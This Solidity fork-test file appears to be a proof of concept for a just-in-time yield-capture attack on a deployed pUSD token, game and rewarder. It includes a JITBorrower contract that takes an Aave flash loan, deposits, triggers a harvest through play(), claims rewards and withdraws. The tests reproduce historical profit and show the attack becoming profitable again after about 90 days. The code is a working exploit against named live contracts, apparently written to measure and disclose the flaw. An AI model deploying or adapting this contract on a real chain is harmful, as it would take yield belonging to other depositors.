// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

interface Vm {
    function createSelectFork(string calldata, uint256) external returns (uint256);
    function warp(uint256) external;
    function prank(address) external;
    function startPrank(address) external;
    function stopPrank() external;
    function envString(string calldata) external returns (string memory);
    function envUint(string calldata) external returns (uint256);
}

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IPUSD is IERC20 {
    function deposit(uint256 assets, address receiver) external returns (uint256);
    function withdraw(uint256 assets, address receiver) external;
    function pendingYieldAssets() external view returns (uint256);
    function eligibleSupply() external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function totalManagedAssets() external view returns (uint256);
    function harvest() external returns (uint256);
}

interface IGame {
    function play() external;
    function lastHarvest() external view returns (uint256);
    function harvestCooldown() external view returns (uint256);
}

interface IRewarder {
    function earned(address) external view returns (uint256);
    function claim(address recipient) external;
    function rewardPerTokenStored() external view returns (uint256);
}

interface IAavePool {
    function flashLoanSimple(address receiverAddress, address asset, uint256 amount, bytes calldata params, uint16 referralCode) external;
    function FLASHLOAN_PREMIUM_TOTAL() external view returns (uint128);
}

contract Ex77ForkTest {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    address constant USDM   = 0xFAfDdbb3FC7688494971a79cc65DCa3EF82079E7;
    address constant PUSD   = 0x4fd02a1A80923cE1D7E70A8719421431Ea286941;
    address constant GAME   = 0xe237cbd7a4A758250b0906EBf2BaBa8CDd88B7C6;
    address constant REWARD = 0x30995ba1eFfEFd23d29d8D97410A0d4be080657b;
    address constant ATOKEN = 0x5dF82810CB4B8f3e0Da3c031cCc9208ee9cF9500;
    address constant AAVE   = 0x7e324AbC5De01d112AfC03a584966ff199741C28;
    address constant TICKET = 0x8cEcD97933c0443E762feF39D072C2343f4fCa81;
    address constant VAULT  = 0x0C2336821E0769AD3e12Bb306992637197791589;
    address constant PRIZE  = 0xbc8582eb31fFd0202d241620c967f5914388888a;
    address constant ATK    = address(0xA11CE);

    bytes32 constant PUSD_CODEHASH = 0xa2d0beb9416362a88ab1e42dc2a62ac5f6348650788737457ff4ea414a474be8;
    bytes32 constant GAME_CODEHASH = 0xd5499df2236a74992542ac4211ed1e69d0f94e584594edbfbcc5822f0ccc2677;
    bytes32 constant REWARD_CODEHASH = 0xcc7d96d8e37da49868822bcef80ed228e531672e84efd499eb7f88d48e423559;
    bytes32 constant AAVE_CODEHASH = 0xd71f8762d173135aed83f08f16f3df6dfc320461c186fdb8dd1122afa4c4d0fc;

    event log_named_uint(string key, uint256 val);
    event log_named_int(string key, int256 val);
    event log_named_bool(string key, bool val);

    function _fork(uint256 blockNo) internal returns (string memory url) {
        url = vm.envString("FORK_RPC_URL");
        vm.createSelectFork(url, blockNo);
    }

    function _fundFromAToken(address to, uint256 amount) internal {
        vm.prank(ATOKEN);
        IERC20(USDM).transfer(to, amount);
    }

    // Live-state assertions and current-state negative controls at the pinned live block.
    function test_live_state_and_negative_controls() public {
        uint256 liveBlock = vm.envUint("LIVE_BLOCK");
        _fork(liveBlock);
        require(keccak256(PUSD.code) == PUSD_CODEHASH, "pUSD codehash changed");
        require(keccak256(GAME.code) == GAME_CODEHASH, "game codehash changed");
        require(keccak256(REWARD.code) == REWARD_CODEHASH, "rewarder codehash changed");
        require(keccak256(AAVE.code) == AAVE_CODEHASH, "aave codehash changed");

        IPUSD pusd = IPUSD(PUSD);
        uint256 pending = pusd.pendingYieldAssets();
        uint256 eligible = pusd.eligibleSupply();
        uint256 supply = pusd.totalSupply();
        uint256 managed = pusd.totalManagedAssets();
        uint256 lastHarvest = IGame(GAME).lastHarvest();
        uint256 cooldown = IGame(GAME).harvestCooldown();
        emit log_named_uint("live_block", liveBlock);
        emit log_named_uint("live_timestamp", block.timestamp);
        emit log_named_uint("pendingYieldAssets", pending);
        emit log_named_uint("eligibleSupply", eligible);
        emit log_named_uint("totalSupply", supply);
        emit log_named_uint("totalManagedAssets", managed);
        emit log_named_uint("lastHarvest", lastHarvest);
        emit log_named_uint("harvestCooldown", cooldown);
        emit log_named_uint("seconds_since_harvest", block.timestamp - lastHarvest);
        emit log_named_uint("rewarder_pUSD", pusd.balanceOf(REWARD));
        emit log_named_uint("aave_usdm_liquidity", IERC20(USDM).balanceOf(ATOKEN));

        require(block.timestamp >= lastHarvest + cooldown, "harvest cooldown not elapsed");
        require(pending < 6e18, "live pending yield no longer below own-capital break-even");

        // Negative control A: deposit + withdraw without play -> zero reward, 1:1 return.
        _fundFromAToken(ATK, 500e18);
        uint256 startA = IERC20(USDM).balanceOf(ATK);
        vm.startPrank(ATK);
        IERC20(USDM).approve(PUSD, type(uint256).max);
        pusd.deposit(500e18, ATK);
        pusd.withdraw(500e18, ATK);
        vm.stopPrank();
        require(IERC20(USDM).balanceOf(ATK) == startA, "roundtrip changed USDm");
        require(IRewarder(REWARD).earned(ATK) == 0, "unexpected reward without play");
        emit log_named_uint("negctrl_no_play_net_usdm_abs", IERC20(USDM).balanceOf(ATK) - startA);

        // Negative control B: play without JIT deposit -> attacker captures zero, loses 3 pUSD ticket cost.
        vm.createSelectFork(vm.envString("FORK_RPC_URL"), liveBlock);
        _fundFromAToken(ATK, 3e18);
        vm.startPrank(ATK);
        IERC20(USDM).approve(PUSD, type(uint256).max);
        pusd.deposit(3e18, ATK);
        pusd.approve(GAME, 3e18);
        IGame(GAME).play();
        vm.stopPrank();
        uint256 earnedNoJit = IRewarder(REWARD).earned(ATK);
        emit log_named_uint("negctrl_no_jit_earned", earnedNoJit);
        emit log_named_uint("negctrl_no_jit_usdm_end", IERC20(USDM).balanceOf(ATK));
        emit log_named_uint("negctrl_no_jit_tickets", IERC20(TICKET).balanceOf(ATK));
        require(earnedNoJit == 0, "non-JIT attacker earned rewards");
        require(IERC20(USDM).balanceOf(ATK) == 0, "non-JIT attacker retained USDm");

        // Current-state JIT with $500 budget (own capital, no flash fee): still net negative.
        vm.createSelectFork(vm.envString("FORK_RPC_URL"), liveBlock);
        uint256 pending2 = pusd.pendingYieldAssets();
        uint256 rewarderBefore = pusd.balanceOf(REWARD);
        uint256 vaultBefore = pusd.balanceOf(VAULT);
        uint256 prizeBefore = pusd.balanceOf(PRIZE);
        _fundFromAToken(ATK, 500e18);
        vm.startPrank(ATK);
        IERC20(USDM).approve(PUSD, type(uint256).max);
        pusd.deposit(500e18, ATK);
        pusd.approve(GAME, 3e18);
        IGame(GAME).play();
        vm.stopPrank();
        uint256 rewarderDelta = pusd.balanceOf(REWARD) - rewarderBefore;
        uint256 vaultDelta = pusd.balanceOf(VAULT) - vaultBefore;
        uint256 prizeDelta = pusd.balanceOf(PRIZE) - prizeBefore;
        uint256 earned = IRewarder(REWARD).earned(ATK);
        vm.prank(ATK);
        IRewarder(REWARD).claim(ATK);
        vm.startPrank(ATK);
        uint256 pbal = pusd.balanceOf(ATK);
        pusd.withdraw(pbal, ATK);
        vm.stopPrank();
        int256 net = int256(IERC20(USDM).balanceOf(ATK)) - int256(500e18);
        emit log_named_uint("negctrl_jit500_pending_before", pending2);
        emit log_named_uint("negctrl_jit500_vault_delta", vaultDelta);
        emit log_named_uint("negctrl_jit500_rewarder_delta", rewarderDelta);
        emit log_named_uint("negctrl_jit500_prize_delta", prizeDelta);
        emit log_named_uint("negctrl_jit500_earned", earned);
        emit log_named_int("negctrl_jit500_net_usdm", net);
        emit log_named_uint("negctrl_jit500_tickets", IERC20(TICKET).balanceOf(ATK));
        require(net < 0, "current-state JIT unexpectedly profitable");

        // Current-state real Aave flashloan cannot repay (net negative -> ERC20 transferFrom reverts).
        vm.createSelectFork(vm.envString("FORK_RPC_URL"), liveBlock);
        JITBorrower b = new JITBorrower();
        bool ok;
        try b.attackFlash(762e18) { ok = true; } catch { ok = false; }
        emit log_named_bool("negctrl_flashloan762_repaid", ok);
        require(!ok, "current-state flashloan unexpectedly repaid");
        emit log_named_uint("dead_borrower_usdm", IERC20(USDM).balanceOf(address(b)));
    }

    // Historical positive control at the last real harvest window (block 33181738).
    function test_historical_real_flashloan_positive() public {
        _fork(33181738);
        uint256 histPendingBefore = IPUSD(PUSD).pendingYieldAssets();
        JITBorrower b = new JITBorrower();
        uint256 balBefore = IERC20(USDM).balanceOf(address(b));
        b.attackFlash(20_460e18);
        uint256 profit = IERC20(USDM).balanceOf(address(b)) - balBefore;
        emit log_named_uint("historical_block", block.number);
        emit log_named_uint("historical_pending_before", histPendingBefore);
        emit log_named_uint("historical_pending_after", IPUSD(PUSD).pendingYieldAssets());
        emit log_named_uint("historical_flashloan_profit_usdm", profit);
        emit log_named_uint("historical_ticket_balance", IERC20(TICKET).balanceOf(address(b)));
        require(profit > 100e18, "historical flashloan profit not reproduced");
    }

    // Future yield-accrual gate: warp timestamps on the live fork and measure pendingYieldAssets.
    function test_future_yield_accrual_gate() public {
        uint256 liveBlock = vm.envUint("LIVE_BLOCK");
        uint256[6] memory dlist = [uint256(0), 16, 66, 90, 155, 297];
        for (uint256 i = 0; i < dlist.length; i++) {
            _fork(liveBlock);
            if (dlist[i] > 0) vm.warp(block.timestamp + dlist[i] * 1 days);
            uint256 y = IPUSD(PUSD).pendingYieldAssets();
            emit log_named_uint("warp_days", dlist[i]);
            emit log_named_uint("warp_timestamp", block.timestamp);
            emit log_named_uint("warp_pendingYieldAssets", y);
        }

        // At +90 days (~17.5 pUSD pending) the flashloan JIT should be positive.
        _fork(liveBlock);
        vm.warp(block.timestamp + 90 days);
        uint256 y90 = IPUSD(PUSD).pendingYieldAssets();
        JITBorrower b = new JITBorrower();
        b.attackFlash(3_700e18);
        uint256 profit90 = IERC20(USDM).balanceOf(address(b));
        emit log_named_uint("warp90_pending", y90);
        emit log_named_uint("warp90_flashloan3700_net_usdm", profit90);
        require(profit90 > 0, "warp90 flashloan expected positive");
    }
}

contract JITBorrower {
    address constant USDM   = 0xFAfDdbb3FC7688494971a79cc65DCa3EF82079E7;
    address constant PUSD   = 0x4fd02a1A80923cE1D7E70A8719421431Ea286941;
    address constant GAME   = 0xe237cbd7a4A758250b0906EBf2BaBa8CDd88B7C6;
    address constant REWARD = 0x30995ba1eFfEFd23d29d8D97410A0d4be080657b;
    address constant AAVE   = 0x7e324AbC5De01d112AfC03a584966ff199741C28;

    function attackFlash(uint256 amount) external {
        IAavePool(AAVE).flashLoanSimple(address(this), USDM, amount, "", 0);
    }

    function onERC721Received(address, address, uint256, bytes calldata) external pure returns (bytes4) {
        return 0x150b7a02;
    }

    function executeOperation(address asset, uint256 amount, uint256 premium, address initiator, bytes calldata)
        external
        returns (bool)
    {
        require(msg.sender == AAVE, "pool");
        require(asset == USDM && initiator == address(this), "bad");
        IERC20(USDM).approve(PUSD, type(uint256).max);
        IPUSD(PUSD).deposit(amount, address(this));
        IPUSD(PUSD).approve(GAME, 3e18);
        IGame(GAME).play();
        IRewarder(REWARD).claim(address(this));
        IPUSD(PUSD).withdraw(IPUSD(PUSD).balanceOf(address(this)), address(this));
        IERC20(USDM).approve(AAVE, amount + premium);
        return true;
    }
}
